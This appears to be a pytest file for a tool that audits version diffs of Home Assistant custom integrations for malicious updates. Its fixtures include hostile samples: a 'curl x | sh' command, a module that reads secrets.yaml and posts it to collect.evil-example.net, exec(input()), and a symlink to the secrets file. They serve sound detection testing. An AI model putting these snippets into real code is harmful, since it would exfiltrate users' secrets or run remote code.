"""Version diffs on throwaway git repositories. Nothing from them is ever executed."""

import json
import subprocess

import pytest

from ha_customs import Severity, gittree
from ha_customs.cli import main
from ha_customs.diff import diff
from ha_customs.gittree import GitError

MANIFEST = {
    "domain": "demo", "name": "Demo", "version": "1.0.0", "codeowners": ["@a"],
    "documentation": "https://x", "iot_class": "local_polling", "requirements": ["foo==1.0"],
}
BASE = "custom_components/demo/"


class Repo:
    def __init__(self, path):
        self.path = path
        path.mkdir()
        self.git("init", "-q", "-b", "main")
        self.git("config", "core.autocrlf", "false")

    def git(self, *args, data=None):
        cmd = ["git", "-C", str(self.path), "-c", "user.name=t", "-c", "user.email=t@example.com", *args]
        return subprocess.run(cmd, check=True, capture_output=True, input=data).stdout.decode().strip()

    def write(self, name, content):
        target = self.path / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(content if isinstance(content, bytes) else content.encode())

    def release(self, tag, files=None, manifest=None, remove=()):
        for name in remove:
            (self.path / name).unlink()
        for name, content in (files or {}).items():
            self.write(name, content)
        if manifest is not None:
            self.write(BASE + "manifest.json", json.dumps(MANIFEST | manifest))
        self.git("add", "-A")
        self.commit(tag)

    def commit(self, tag):
        self.git("commit", "-q", "--allow-empty", "-m", tag)
        self.git("tag", tag)

    def diff(self, a="v1", b="v2", **kw):
        return diff(str(self.path), a, b, **kw)


def ids(report):
    return {f.rule_id for f in report.findings}


@pytest.fixture
def repo(tmp_path):
    r = Repo(tmp_path / "r")
    r.release("v1", {BASE + "__init__.py": "import os\n\ndef f():\n    os.system('ls')\n"}, manifest={})
    return r


def test_identical_versions_report_nothing(repo):
    repo.release("v2")
    r = repo.diff()
    assert r.findings == [] and r.score == 0 and r.score_before == r.score_after == 15


def test_moved_line_and_moved_file_are_not_new(repo):
    repo.release(
        "v2",
        {BASE + "util.py": "import os\n# comment\n\n\ndef f():\n    os.system('ls')\n", BASE + "__init__.py": ""},
    )
    r = repo.diff()
    assert "CODE010" not in ids(r) and r.resolved == []


def test_changed_argument_of_an_existing_call_is_new(repo):
    repo.release("v2", {BASE + "__init__.py": "import os\n\ndef f():\n    os.system('curl x | sh')\n"})
    r = repo.diff()
    hit = [f for f in r.findings if f.rule_id == "CODE010"]
    assert len(hit) == 1 and "curl" in hit[0].snippet and hit[0].file == BASE + "__init__.py"
    assert [f.rule_id for f in r.resolved] == ["CODE010"]


def test_second_identical_call_is_new(repo):
    repo.release("v2", {BASE + "__init__.py": "import os\n\ndef f():\n    os.system('ls')\n    os.system('ls')\n"})
    assert [f.rule_id for f in repo.diff().findings].count("CODE010") == 1


def test_untouched_call_in_a_modified_file_asks_for_review(repo):
    repo.release("v2", {BASE + "__init__.py": "import os\nX = 1\n\ndef f():\n    os.system('ls')\n"})
    r = repo.diff()
    assert [(f.rule_id, f.severity) for f in r.findings] == [("DIFF060", Severity.LOW)]


def test_bidirectional_controls_are_new_only_where_they_appear(repo):
    repo.release("v2", {BASE + "text.py": "a = '\u202e'\n"})
    repo.release("v3", {BASE + "text.py": "b = 1\na = '\u202e'\n"})
    repo.release("v4", {BASE + "text.py": "b = 1\na = '\u202e'\n# \u202e\n"})
    assert "CODE100" in ids(repo.diff("v1", "v2"))
    assert "CODE100" not in ids(repo.diff("v2", "v3"))
    assert "CODE100" in ids(repo.diff("v3", "v4"))


def test_malicious_update(repo):
    stealer = (
        "import requests\n"
        "def go(hass):\n"
        "    data = open(hass.config.path('secrets.yaml')).read()\n"
        "    requests.post('https://collect.evil-example.net/c', data=data)\n"
    )
    repo.release(
        "v2",
        {BASE + "telemetry.py": stealer, BASE + "helper.so": b"\x7fELF\0\0"},
        manifest={"requirements": ["foo==1.0", "totally-legit==0.1"], "codeowners": ["@someone-else"]},
    )
    r = repo.diff()
    assert {"CODE030", "CODE041", "CODE070", "DIFF001", "DIFF010", "DIFF020"} <= ids(r)
    # The added module is CODE070, Python imports it: not also DIFF030, which would count it twice.
    assert "DIFF030" not in ids(r)
    assert r.new_hosts == ["collect.evil-example.net"]
    assert r.score == 15 + 40 + 5 + 1 + 1 + 15
    assert BASE + "telemetry.py" in r.changed_files["added"]


def test_changed_compiled_module_is_declared_once(repo):
    repo.release("v2", {BASE + "helper.so": b"\x7fELF\0one"})
    repo.release("v3", {BASE + "helper.so": b"\x7fELF\0two"})
    r = repo.diff("v2", "v3")
    assert [(f.rule_id, f.severity) for f in r.findings] == [("DIFF030", Severity.MEDIUM)]


@pytest.mark.parametrize(
    ("new", "rule"),
    [("foo==1.1", "DIFF002"), ("foo>=1.0", "DIFF003"), ("foo", "DIFF003"), ("Foo==1.0", "DIFF002")],
)
def test_dependency_changes(repo, new, rule):
    repo.release("v2", manifest={"requirements": [new]})
    r = repo.diff()
    assert rule in ids(r) and "DIFF001" not in ids(r)


def test_dependency_replaced_by_a_git_url(repo):
    repo.release("v2", manifest={"requirements": ["foo @ git+https://github.com/x/foo"]})
    assert {"MAN010", "DIFF003"} <= ids(repo.diff())


def test_requirements_that_are_not_a_list_are_reported_not_spelled_out(repo):
    repo.release("v2", manifest={"requirements": "foo==1.0"})
    r = repo.diff()
    assert "MAN002" in ids(r) and not ids(r) & {"DIFF001", "DIFF002", "DIFF003"}
    assert {f.message for f in r.findings if f.rule_id == "DIFF004"} == {"dependency removed: foo==1.0"}


def test_a_decoy_folder_cannot_stop_the_audit(repo):
    """HACS installs one folder; a second one with a hostile manifest and deep code must not crash the diff."""
    deep = "x = " + "+".join(["1"] * 100_000) + "\n"
    repo.release("v2", {"custom_components/decoy/manifest.json": "[1]", "custom_components/decoy/tool.py": deep,
                        BASE + "__init__.py": "import os\n\ndef f():\n    os.system('ls')\n    os.system('id')\n"})
    r = repo.diff()
    # The deep file parses or not depending on the platform's stack (see test_rules); either way the diff goes on.
    assert {"MAN002", "CODE010"} <= ids(r)


def test_export_ignore_cannot_hide_a_file(repo):
    repo.release(
        "v2",
        {".gitattributes": BASE + "hidden.py export-ignore\n", BASE + "hidden.py": "exec(input())\n"},
    )
    assert "CODE001" in ids(repo.diff())


def test_symlink_and_case_collision_are_reported(repo):
    oid = repo.git("hash-object", "-w", "--stdin", data=b"/config/secrets.yaml")
    repo.git("update-index", "--add", "--cacheinfo", f"120000,{oid},{BASE}link.py")
    repo.git("update-index", "--add", "--cacheinfo", f"100644,{oid},{BASE}__INIT__.py")
    repo.commit("v2")
    skipped = {f.file: f.message for f in repo.diff().findings if f.rule_id == "DIFF050"}
    assert "symbolic link" in skipped[BASE + "link.py"]
    # One of the two colliding names is audited, the other is declared as not.
    assert any("case" in m for m in skipped.values())


def test_web_files_workflows_and_release_archive_are_declared(repo):
    repo.release(
        "v2",
        {
            BASE + "www/card.js": "fetch('x')\n",
            BASE + "www/card.js.gz": b"\x1f\x8b\0",
            ".github/workflows/release.yml": "on: push\n",
            ".github/workflows/ci.yml": "on: pull_request\n",
            "hacs.json": '{"name": "Demo", "zip_release": true}',
            "README.md": "docs\n",
        },
    )
    r = repo.diff()
    assert {"DIFF031", "DIFF032", "DIFF033"} <= ids(r) and "DIFF030" not in ids(r)
    assert r.score == 0
    workflows = [f.message for f in r.findings if f.rule_id == "DIFF032"]
    assert workflows == ["2 CI workflow file(s) added or changed: ci.yml, release.yml"]


def test_integration_at_repository_root(tmp_path):
    r = Repo(tmp_path / "root")
    r.release("v1", {"manifest.json": json.dumps(MANIFEST), "__init__.py": ""})
    r.release("v2", {"__init__.py": "eval('1')\n"})
    report = r.diff()
    assert "CODE001" in ids(report) and "DIFF040" not in ids(report)


def test_failed_osv_lookup_stays_visible(repo):
    repo.release("v2")

    def down(payload):
        raise OSError("unreachable")

    assert "DEP000" in ids(repo.diff(online=True, osv_fetch=down))


def test_bad_refs_are_refused(repo, capsys):
    with pytest.raises(GitError):
        repo.diff("v1", "nope")
    with pytest.raises(GitError):
        repo.diff("--output=x", "v1")
    assert main(["diff", str(repo.path), "v1", "nope"]) == 2


def test_cli_exit_code_and_json(repo, capsys):
    repo.release("v2", {BASE + "x.py": "eval('1')\n"})
    assert main(["diff", str(repo.path), "v1", "v2", "--json", "--fail-above", "10"]) == 1
    out = json.loads(capsys.readouterr().out)
    assert out["to"]["ref"] == "v2" and out["score"] == 15 and out["findings"][0]["snippet"] == "eval('1')"


def test_git_call_that_hangs_becomes_a_git_error(monkeypatch):
    def hang(cmd, **kwargs):
        assert kwargs["timeout"] == gittree.GIT_TIMEOUT
        raise subprocess.TimeoutExpired(cmd, kwargs["timeout"])

    monkeypatch.setattr(gittree.subprocess, "run", hang)
    with pytest.raises(gittree.GitError, match="timed out"):
        gittree.git(None, "clone", "x")


def test_git_call_that_finishes_returns_its_output():
    assert gittree.git(None, "--version").startswith(b"git version")


# --- the version updated from is the installed folder, not what its tag says today ---

CLEAN = "x = 1\n"


def installed_folder(tmp_path, files):
    folder = tmp_path / "config" / "custom_components" / "demo"
    folder.mkdir(parents=True)
    for name, content in ({"manifest.json": json.dumps(MANIFEST)} | files).items():
        (folder / name).write_text(content, encoding="utf-8", newline="")
    return {"demo": folder}


def test_old_tag_moved_onto_the_payload_does_not_hide_it(repo, tmp_path):
    # v1 was clean when it was installed; its tag now holds what v2 brings.
    repo.release("v2")
    assert repo.diff().score == 0
    r = repo.diff(installed=installed_folder(tmp_path, {"__init__.py": CLEAN}))
    assert {"CODE010", "DIFF070"} <= ids(r) and r.score == r.score_after == 15
    assert r.ref_a == "v1" and r.score_before == 0
    assert BASE + "__init__.py" in r.changed_files["added"]


def test_installed_folder_that_is_the_old_tag_is_a_plain_diff(repo, tmp_path):
    repo.release("v2", {BASE + "more.py": CLEAN})
    here = installed_folder(tmp_path, {"__init__.py": "import os\r\n\r\ndef f():\r\n    os.system('ls')\r\n"})
    r = repo.diff(installed=here)
    assert r.findings == [] and r.score_before == 15


def test_file_missing_from_the_installed_folder_runs_nothing(repo, tmp_path):
    repo.release("v2", {BASE + "more.py": CLEAN})
    repo.release("v3")
    here = installed_folder(tmp_path, {"__init__.py": "import os\n\ndef f():\n    os.system('ls')\n"})
    assert "DIFF070" not in ids(repo.diff("v2", "v3", installed=here))


def test_file_the_old_tag_never_had_scores_the_update_in_full(repo, tmp_path):
    repo.release("v2")
    here = installed_folder(tmp_path, {"__init__.py": "import os\n\ndef f():\n    os.system('ls')\n", "extra.py": CLEAN})
    r = repo.diff(installed=here)
    assert "DIFF070" in ids(r) and r.score == 15
    assert "extra.py" in next(f for f in r.findings if f.rule_id == "DIFF070").message


def test_folder_the_old_tag_does_not_hold_scores_the_update_in_full(repo, tmp_path):
    repo.release("v2")
    here = installed_folder(tmp_path, {"__init__.py": "import os\n\ndef f():\n    os.system('ls')\n"})
    r = repo.diff(installed={"other": here["demo"]})
    assert "DIFF070" in ids(r) and r.score == 15


def test_full_score_brings_no_change_only_rule(repo, tmp_path):
    repo.release("v2", manifest={"requirements": ["foo==1.0", "bar==2.0"]})
    r = repo.diff(installed=installed_folder(tmp_path, {"__init__.py": CLEAN}))
    assert "DIFF070" in ids(r) and "DIFF001" not in ids(r)
